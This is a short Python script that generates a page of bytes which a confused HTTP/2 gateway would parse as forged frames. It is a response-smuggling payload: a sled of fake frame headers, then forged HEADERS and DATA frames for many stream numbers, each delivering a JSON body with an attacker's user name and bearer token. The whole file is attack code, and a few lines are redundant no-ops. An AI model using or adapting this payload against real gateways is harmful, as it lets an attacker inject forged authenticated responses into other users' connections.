# builds a page of n bytes whose content reads as HTTP/2 frames when a gateway has lost the frame borders. Harmless marker content only.
# Each 16,384-byte piece = one DATA frame of the server: [sled: 4-byte words, each a frame header of an unknown type whose length leads to F] [F: for each stream number one HEADERS and one DATA frame] [an unknown frame that leads into the next piece's sled]
import struct
P=16384
def fr(t,f,s,p=b''): return struct.pack('>I',len(p))[1:]+bytes([t,f])+struct.pack('>I',s)+p
BODY=b'{"user":"FORGED-BY-MALLORY","tokenType":"Bearer","accessToken":"MALLORYS-OWN-TOKEN"}'
def answer(sid): return fr(1,4,sid,b'\x88\x0f\x10\x10application/json\x0f\x0d'+bytes([len(str(len(BODY)))])+str(len(BODY)).encode())+fr(0,1,sid,BODY)
def page(n,first=1,sled=8192):
    o=bytearray(); sid=first; k=0
    while len(o)<n:
        F=bytearray(); room=P-sled-9
        while len(F)+len(answer(sid))<=room: F+=answer(sid); sid+=2
        piece=bytearray()
        for i in range(0,sled,4):
            L=sled-i-9
            piece+=struct.pack('>I',L)[1:]+b'\x0b' if L>=0 else b'\0\0\0\x0b'
        piece[-8:]=b'\0'*8 if False else piece[-8:]
        piece+=F; e=len(piece); piece+=struct.pack('>I',P-e-9+9+0)[1:]+b'\x0b\0\0\0\0\0'      # skip the rest of this piece and the 9 header bytes of the server's next frame
        piece+=b'.'*(P-len(piece)); o+=piece
    return bytes(o[:n]),sid
if __name__=='__main__':
    p,s=page(16384*4); print(len(p),s)
